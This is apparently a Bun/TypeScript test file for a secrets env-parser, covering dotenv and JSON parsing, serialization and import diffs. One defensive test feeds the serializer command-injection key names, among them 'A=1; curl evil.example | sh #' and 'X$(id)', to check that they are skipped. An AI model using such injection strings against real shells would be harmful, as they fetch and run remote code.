import { describe, expect, test } from 'bun:test'
import {
  detectAndParseSecrets,
  diffSecretImport,
  parseDotEnv,
  parseJsonSecrets,
  serializeSecrets,
} from './env-parser'

describe('parseDotEnv', () => {
  test('ignores comments, blank lines, and CRLF endings', () => {
    const input = [
      '# Top level comment',
      '   # Indented comment',
      '',
      '   \t  ',
      'FOO=bar',
      'BAZ=qux',
      '',
    ].join('\r\n')

    const result = parseDotEnv(input)
    expect(result.entries).toEqual({ FOO: 'bar', BAZ: 'qux' })
    expect(result.warnings).toEqual([])
  })

  test('strips export prefix and whitespace around key and value', () => {
    const input = [
      'export API_KEY=secret_123',
      '  export   REGION = us-east-1  ',
      'export QUOTED_VAL="hello world"',
    ].join('\n')

    const result = parseDotEnv(input)
    expect(result.entries).toEqual({
      API_KEY: 'secret_123',
      REGION: 'us-east-1',
      QUOTED_VAL: 'hello world',
    })
    expect(result.warnings).toEqual([])
  })

  test('handles single, double, and backtick quoted values', () => {
    const input = [
      `SINGLE='hello \\n world # not a comment'`,
      `DOUBLE="hello \\"quoted\\" world"`,
      'BACKTICK=`value with "double" and \'single\' quotes`',
    ].join('\n')

    const result = parseDotEnv(input)
    expect(result.entries).toEqual({
      SINGLE: 'hello \\n world # not a comment',
      DOUBLE: 'hello "quoted" world',
      BACKTICK: `value with "double" and 'single' quotes`,
    })
    expect(result.warnings).toEqual([])
  })

  test('unescapes \\n, \\r, \\t, \\", \\\\, and \\$ inside double quotes', () => {
    const input = ['ESCAPED="line1\\nline2\\r\\n\\t\\"quote\\"\\\\slash\\$var\\x"'].join('\n')

    const result = parseDotEnv(input)
    expect(result.entries).toEqual({
      ESCAPED: 'line1\nline2\r\n\t"quote"\\slash$var\\x',
    })
    expect(result.warnings).toEqual([])
  })

  test('parses multiline quoted values across double, single, and backtick quotes', () => {
    const input = [
      'PEM="-----BEGIN PUBLIC KEY-----',
      'MCowBQYDK2VwAyEAtest',
      '-----END PUBLIC KEY-----"',
      "SINGLE_MULTI='line one",
      "line two'",
      'BACKTICK_MULTI=`alpha',
      'beta`',
      'AFTER=ok',
    ].join('\n')

    const result = parseDotEnv(input)
    expect(result.entries).toEqual({
      PEM: '-----BEGIN PUBLIC KEY-----\nMCowBQYDK2VwAyEAtest\n-----END PUBLIC KEY-----',
      SINGLE_MULTI: 'line one\nline two',
      BACKTICK_MULTI: 'alpha\nbeta',
      AFTER: 'ok',
    })
    expect(result.warnings).toEqual([])
  })

  test('strips inline comments after unquoted values while preserving non-spaced #', () => {
    const input = [
      'HOST=localhost # local dev host',
      'PORT=8200\t# default openbao port',
      'COLOR=#ff00aa',
      'URL=https://example.com/path#anchor # trailing comment',
      'QUOTED="keep # hash" # comment after quote',
    ].join('\n')

    const result = parseDotEnv(input)
    expect(result.entries).toEqual({
      HOST: 'localhost',
      PORT: '8200',
      COLOR: '#ff00aa',
      URL: 'https://example.com/path#anchor',
      QUOTED: 'keep # hash',
    })
    expect(result.warnings).toEqual([])
  })

  test('warns on duplicate keys and keeps the last value', () => {
    const input = ['DB_HOST=first.local', 'DB_PORT=5432', 'DB_HOST=second.local'].join('\n')

    const result = parseDotEnv(input)
    expect(result.entries).toEqual({
      DB_HOST: 'second.local',
      DB_PORT: '5432',
    })
    expect(result.warnings).toEqual([
      {
        line: 3,
        message: 'Duplicate key "DB_HOST" overwrote earlier value',
      },
    ])
  })

  test('warns on malformed lines without "=" and invalid key names', () => {
    const input = [
      'VALID_KEY=ok',
      'MISSING_EQUALS_LINE',
      '123_INVALID=still_parsed',
      'ANOTHER_GOOD=yes',
    ].join('\n')

    const result = parseDotEnv(input)
    expect(result.entries).toEqual({
      VALID_KEY: 'ok',
      '123_INVALID': 'still_parsed',
      ANOTHER_GOOD: 'yes',
    })
    expect(result.warnings).toEqual([
      {
        line: 2,
        message: 'Ignored line without \'=\': "MISSING_EQUALS_LINE"',
      },
      {
        line: 3,
        message: 'Invalid key name "123_INVALID"',
      },
    ])
  })

  test('warns on unterminated quotes and tracks accurate start line', () => {
    const input = ['FIRST=1', 'BROKEN="this never closes', 'still inside quote'].join('\n')

    const result = parseDotEnv(input)
    expect(result.entries).toEqual({
      FIRST: '1',
      BROKEN: 'this never closes\nstill inside quote',
    })
    expect(result.warnings).toEqual([
      {
        line: 2,
        message: 'Unterminated quote for key "BROKEN"',
      },
    ])
  })
})

describe('parseJsonSecrets & detectAndParseSecrets', () => {
  test('parses valid flat JSON with strings, numbers, booleans, and skips nulls', () => {
    const input = JSON.stringify({
      DATABASE_URL: 'postgres://localhost/app',
      PORT: 8200,
      DEBUG: true,
      DISABLED: false,
      EMPTY_NULL: null,
    })

    const parsed = parseJsonSecrets(input)
    expect(parsed.warnings).toEqual([])
    expect(parsed.entries).toEqual({
      DATABASE_URL: 'postgres://localhost/app',
      PORT: '8200',
      DEBUG: 'true',
      DISABLED: 'false',
    })
    expect('EMPTY_NULL' in parsed.entries).toBe(false)
  })

  test('throws on invalid JSON or nested objects in parseJsonSecrets', () => {
    expect(() => parseJsonSecrets('{bad json')).toThrow()
    expect(() => parseJsonSecrets(JSON.stringify({ nested: { a: 1 } }))).toThrow()
    expect(() => parseJsonSecrets(JSON.stringify(['array']))).toThrow()
  })

  test('detectAndParseSecrets selects json for valid JSON object input', () => {
    const detected = detectAndParseSecrets(
      '  {"API_KEY": "abc", "RETRIES": 3, "LIVE": false, "DROP": null}  ',
    )
    expect(detected.format).toBe('json')
    expect(detected.result.entries).toEqual({
      API_KEY: 'abc',
      RETRIES: '3',
      LIVE: 'false',
    })
    expect(detected.result.warnings).toEqual([])
  })

  test('detectAndParseSecrets falls back to dotenv for non-JSON or invalid JSON starting with "{"', () => {
    const plainEnv = detectAndParseSecrets('FOO=bar\nNUM=42')
    expect(plainEnv.format).toBe('dotenv')
    expect(plainEnv.result.entries).toEqual({ FOO: 'bar', NUM: '42' })

    const malformedJsonFallback = detectAndParseSecrets('{not_json=1\nREAL_KEY=value')
    expect(malformedJsonFallback.format).toBe('dotenv')
    expect(malformedJsonFallback.result.entries['REAL_KEY']).toBe('value')
    expect(malformedJsonFallback.result.warnings.length).toBeGreaterThan(0)
  })
})

describe('serializeSecrets', () => {
  const sampleEntries: Record<string, string> = {
    Z_SIMPLE: 'plain_value',
    A_EMPTY: '',
    B_SPACES: 'hello world',
    C_HASH: 'color#123',
    D_QUOTES: `say "hi" and 'bye'`,
    E_MULTILINE: 'line1\nline2\rline3',
    F_SLASH: 'path\\to\\file',
  }

  test('serializes dotenv format sorted by key and round-trips through parseDotEnv', () => {
    const serialized = serializeSecrets(sampleEntries, 'dotenv')
    const lines = serialized.split('\n')
    expect(lines[0]).toBe('A_EMPTY=""')
    expect(lines[lines.length - 1]).toBe('Z_SIMPLE=plain_value')

    const reparsed = parseDotEnv(serialized)
    expect(reparsed.warnings).toEqual([])
    expect(reparsed.entries).toEqual(sampleEntries)
  })

  test('serializes json format sorted by key and round-trips through parseJsonSecrets', () => {
    const serialized = serializeSecrets(sampleEntries, 'json')
    const keysOrder = Object.keys(JSON.parse(serialized) as Record<string, string>)
    expect(keysOrder).toEqual([
      'A_EMPTY',
      'B_SPACES',
      'C_HASH',
      'D_QUOTES',
      'E_MULTILINE',
      'F_SLASH',
      'Z_SIMPLE',
    ])

    const reparsed = parseJsonSecrets(serialized)
    expect(reparsed.warnings).toEqual([])
    expect(reparsed.entries).toEqual(sampleEntries)
  })

  test('serializes shell format with POSIX single-quote escaping and round-trips standard values', () => {
    const shellEscaped = serializeSecrets(
      {
        B_QUOTE: "it's ok",
        A_TOKEN: 'tok_123',
      },
      'shell',
    )
    expect(shellEscaped).toBe(`export A_TOKEN='tok_123'\nexport B_QUOTE='it'"'"'s ok'`)

    const roundTripEntries: Record<string, string> = {
      API_URL: 'https://api.example.com',
      FEATURE_FLAGS: '{"a":true,"b":false}',
      MULTILINE_CERT: 'line1\nline2',
      SPACE_VAL: 'two words # keep',
    }
    const serializedShell = serializeSecrets(roundTripEntries, 'shell')
    const reparsed = parseDotEnv(serializedShell)
    expect(reparsed.warnings).toEqual([])
    expect(reparsed.entries).toEqual(roundTripEntries)
  })

  test('neutralizes unsafe shell and dotenv key names to prevent injection', () => {
    const shell = serializeSecrets(
      {
        SAFE_KEY: 'ok',
        'A=1; curl evil.example | sh #': 'pwn',
        'X$(id)': 'pwn2',
      },
      'shell',
    )
    expect(shell).toContain("export SAFE_KEY='ok'")
    expect(shell).not.toContain('export A=1')
    expect(shell).not.toContain('export X$(id)')
    expect(shell).toContain('# skipped invalid shell identifier:')

    const dotenv = serializeSecrets(
      {
        GOOD: '1',
        'BAD=KEY\nINJECT': '2',
      },
      'dotenv',
    )
    expect(dotenv).toContain('GOOD=1')
    expect(dotenv).toContain('# skipped invalid dotenv key:')
  })
})

describe('diffSecretImport', () => {
  const current: Record<string, string> = {
    KEEP_SAME: 'v1',
    WILL_CHANGE: 'old',
    ONLY_CURRENT: 'existing',
  }

  const incoming: Record<string, string> = {
    KEEP_SAME: 'v1',
    WILL_CHANGE: 'new',
    NEW_KEY: 'added_val',
  }

  test('merge mode reports added, changed, unchanged and omits keys absent from incoming', () => {
    const diff = diffSecretImport({ current, incoming, mode: 'merge' })
    expect(diff).toEqual([
      { key: 'KEEP_SAME', status: 'unchanged', currentValue: 'v1', incomingValue: 'v1' },
      { key: 'NEW_KEY', status: 'added', incomingValue: 'added_val' },
      { key: 'WILL_CHANGE', status: 'changed', currentValue: 'old', incomingValue: 'new' },
    ])
  })

  test('replace mode reports added, changed, unchanged, and removed in sorted key order', () => {
    const diff = diffSecretImport({ current, incoming, mode: 'replace' })
    expect(diff).toEqual([
      { key: 'KEEP_SAME', status: 'unchanged', currentValue: 'v1', incomingValue: 'v1' },
      { key: 'NEW_KEY', status: 'added', incomingValue: 'added_val' },
      { key: 'ONLY_CURRENT', status: 'removed', currentValue: 'existing' },
      { key: 'WILL_CHANGE', status: 'changed', currentValue: 'old', incomingValue: 'new' },
    ])
  })
})
